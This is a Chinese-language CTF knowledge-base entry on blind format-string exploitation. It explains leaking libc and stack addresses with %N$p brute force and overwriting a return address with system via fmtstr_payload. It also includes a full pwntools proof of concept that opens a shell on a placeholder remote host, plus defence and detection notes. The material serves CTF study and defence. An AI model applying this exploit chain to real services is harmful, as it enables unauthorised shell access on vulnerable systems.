---
id: binary-pwn-format-string-blind-brute-np-libc-low12-stack-leak-ret-system
title: 盲打格式化字符串不走 dump：%N$p 爆破找 libc 指针（低 3 位匹配 libc 偏移）、%p 泄栈定位返回地址槽，fmtstr_payload 字节写把返回地址改成 system 并在栈上放 /bin/sh
type: scenario
domain: binary
path: binary/pwn/format-string
technique: blind-format-string-brute-np-libc-low12-ret-system
tags:
- pwn
- format-string
- blind
- x86
- libc-leak
- stack-leak
- fmtstr-payload
- ret2system
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:32:10+08:00'
  notes: 已对照原文与4张截图核对：%N$p 爆破(0..500)、低3位 libc 偏移 0x18637、%p 泄栈、fmtstr_payload(7,...,write_size=byte) 改返回地址为 system 并在 payload+0x100 放 /bin/sh 均与原文一致；PoC 为等价改写且远程地址已占位；未本机复跑。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-blind-brute-np-libc-low12-stack-leak-ret-system/
draft: false
kb_aliases:
- 盲格式化字符串 无附件
- 盲打 fmtstr 爆破 %N$p
- libc 后三位匹配偏移
- 无 dump 盲打格式化字符串
- fmtstr_payload 改返回地址 system
- blind format pwn
---

## 一句话结论

在没有二进制附件的盲打格式化字符串题里，若 `%s` dump 路线走不通，可以「硬上」：先用 `for i in 0..500: "%i$p"` 把栈上各参数位置的值全打出来，挑一个 libc 指针用它的低 3 位十六进制（ASLR 下页内偏移不变）在提供的 libc 里比对出符号偏移（本例 0x18637，`__libc_start_main` 附近）算出 libc 基址与 `system`；再用首次 `%p` 泄漏的栈地址，加本地等价程序调试出的偏移（`%7$p`，7×4+4）定位返回地址槽，最后 `fmtstr_payload(7, {返回地址: system, ...: 栈上缓冲地址}, write_size='byte')` 字节级改返回地址为 `system` 并把 `/bin/sh` 放在栈上（payload 补到 0x100 后追加），即可 getshell。

## 原理

- **盲测发现格式化字符串**：没有附件时先拿常见漏洞试探。发送 `%p%p%p%p` 直接把栈上的值打印出来（原文回显 `0xff9cb88c0x4000xff9cbd340x1ae23c`），格式化字符串漏洞成立；`0x10000` 个 `a` 测试没打崩，说明没有可用的栈溢出。
- **不做 dump 的两条路**：原文提到盲 pwn 格式化字符串要么按 ctf-wiki 的 `%s` dump 把二进制拉下来，要么“硬上”——不断泄漏地址半猜式做题。作者 dump 没成功，转走爆破。
- **%N$p 爆破栈**：`for i in range(0,500): p.sendline("%"+str(i)+"p")`，人工观察哪几个位置是 libc 地址（0xf7…/0x7f…）。本例选中的地址是 `%267$p` → `0xf75a7637`。
- **低 3 位匹配 libc 偏移**：ASLR 以页（0x1000）为粒度随机化，libc 地址的低 12 位固定。把题目提供的 libc 拖进 IDA，拿泄漏地址的低 3 位 `637`（以及相对 `__libc_start_main` 的位置）比对出偏移 `0x18637`，于是 `libc_base = leaked - 0x18637`，再算 `system = libc_base + libc.symbols['system']`、`/bin/sh` 串地址。
- **%p 泄栈 + 本地复刻定偏移**：第一次 `%p` 打印的是 esp+0 位置上的一个栈地址（作者在本地写等价小程序 `scanf("%s", s); printf(s);` 用 gdb 调试确认：第一个参数即 esp+0 的地址；由此按实测参数偏移 `7*4+4` 算出返回地址所在槽位）。`stack` 泄漏 + 相对偏移就能算出返回地址和栈上缓冲的地址。
- **fmtstr_payload 字节写**：`fmtstr_payload(7, {stack-4*8: system, stack-4*6: stack+0x100}, write_size='byte')` 用 `%hhn` 逐字节把返回地址槽写成 `system`、把另一槽写成指向栈上缓冲的指针；payload 用 `ljust(0x100)` 补齐后追加 `/bin/sh\0`（字符串就落在 `stack+0x100`）。
- **被堵的其它出口**：作者先试了 `__malloc_hook`/`__free_hook` 覆盖（printf/free 时会调用）不可用，GOT 覆盖也不行（猜测题目屏蔽了相关操作），且题目提示不能用 one_gadget，所以只能走 `system` 并把 `/bin/sh` 写到栈上。

## 触发条件

- 远程 pwn 服务存在 `printf(user_input)` 型格式化字符串漏洞，且没有给二进制（盲打）。
- 格式化字符串能多次输入（循环/保持连接），`%n` 未被禁用/过滤。
- 题目提供与远端一致的 libc 文件（用于比对偏移）；ASLR 开启但页内低 12 位不变。
- 程序可经格式化字符串写栈上的返回地址（栈可写、未受其它保护阻止 `%n` 写入）。
- 没有可用的 one_gadget 约束（或 one_gadget 被题目禁用），需要 `system("/bin/sh")`。

## 利用步骤

1. 探漏洞：`%p%p%p%p` 看是否回显栈上值；用 `0x10000` 个 `a` 测栈溢出（本例没有）。
2. `%i$p` 爆破：发送 `%1$p`…`%500$p`，挑出 libc 地址（形如 0xf7xxxxxx / 0x7fxxxxxx）。
3. 低 3 位比对 libc：在 IDA 打开提供的 libc，找与泄漏地址低 3 位（及相对位置）匹配的符号偏移（本例 `__libc_start_main` 附近 0x18637）→ `libc_base = leak - 0x18637`。
4. 计算 `system = libc_base + libc.symbols['system']` 和 `/bin/sh` 地址（备用）。
5. 发送 `%p` 得栈地址 `stack`；本地写等价程序 gdb 调出「%1$p 是 esp+0、返回地址在 `7*4+4` 偏移」的对应关系（不同编译环境需自测）。
6. 构造 `fmtstr_payload(7, {stack-4*8: system, stack-4*6: stack+0x100}, write_size='byte')`，`ljust(0x100)` 后追加 `/bin/sh\0` 发送。
7. 等待 printf 返回跳到 `system`，得到 shell。

## PoC

原文 exp（整理为 Python3 风格）：

```python
from pwn import *
p = remote('target', 44444)
libc = ELF('./libc.so.6')

p.sendline('%267$p')                       # 爆破循环 0..500 中选中的 libc 指针位置
libc_base = int(p.recv(), 16) - 0x18637    # 0x18637：泄漏地址低 3 位与 libc 比对所得偏移
system = libc_base + libc.symbols['system']
binsh  = libc_base + next(libc.search(b'/bin/sh'))

p.sendline('%p')                           # 第一个参数：esp+0 的栈地址
stack = int(p.recv(), 16)

payload = fmtstr_payload(7, {stack - 4 * 8: system, stack - 4 * 6: stack + 0x100}, write_size='byte')
payload = payload.ljust(0x100, b'\x00') + b'/bin/sh\x00'
p.sendline(payload)
p.interactive()
```

说明：原文是 Python2 脚本（`print e.search("/bin/sh").next()` 等），上面做了等价改写；`%267$p` 是该实例爆破到的位置，换目标需重新扫描；`stack-4*8`、`stack-4*6` 由原文脚本直接给出（对应返回地址槽与相邻槽），`/bin/sh\0` 位于 payload 偏移 0x100（`stack+0x100`）。原文未给出 `one = 0x3a812 + libc_offset` 的后续使用（该题提示 one_gadget 不可用）。

## 变体与关联

- 有二进制/dump 可行时走 dump 路线：[[ctf-pwn-blind-format-string-dump-binary-got-hijack]]、[[binary-pwn-format-string-blind-dump-64bit-page-limit-strlen-got]]；免 dump 的 DynELF 路线：[[binary-pwn-format-string-blind-dynelf-no-dump-libc-resolve]]。
- 变体：有 one_gadget 可用时可不写 `/bin/sh`；`__malloc_hook`/`__free_hook`/GOT 覆盖可用时改走 hook/GOT（本例题被屏蔽不可用）。
- 关联：64 位格式化字符串的栈上参数读取还涉及寄存器转存区（rsi/rdx/rcx/r8/r9 先于栈），偏移需另测。
- 边界：`%n` 被过滤、连接一次性、地址随机化到页内偏移也变（如非 mmap 对齐）、或返回地址受保护时该链失败。

## 检测与防御

- 程序侧：禁止把用户输入当格式串（`printf("%s", buf)`）；编译加 `-Wformat-security`、`-D_FORTIFY_SOURCE=2`。
- 系统侧（防利用）：`%n` 难以完全禁用时可用 seccomp 限制；开启 ASLR 与 PIE 增加盲打难度；CTF 中可在沙箱中禁用 hook/GOT 写（如原文环境）。
- 检测：服务端日志里出现 `%p`/`%N$p`/`%n` 等格式化字符串特征请求；同一连接连续快速发送大量 `%<n>$p`（爆破）。
- 响应：限制异常输入；对暴露的 printf 调用做代码审计与替换。
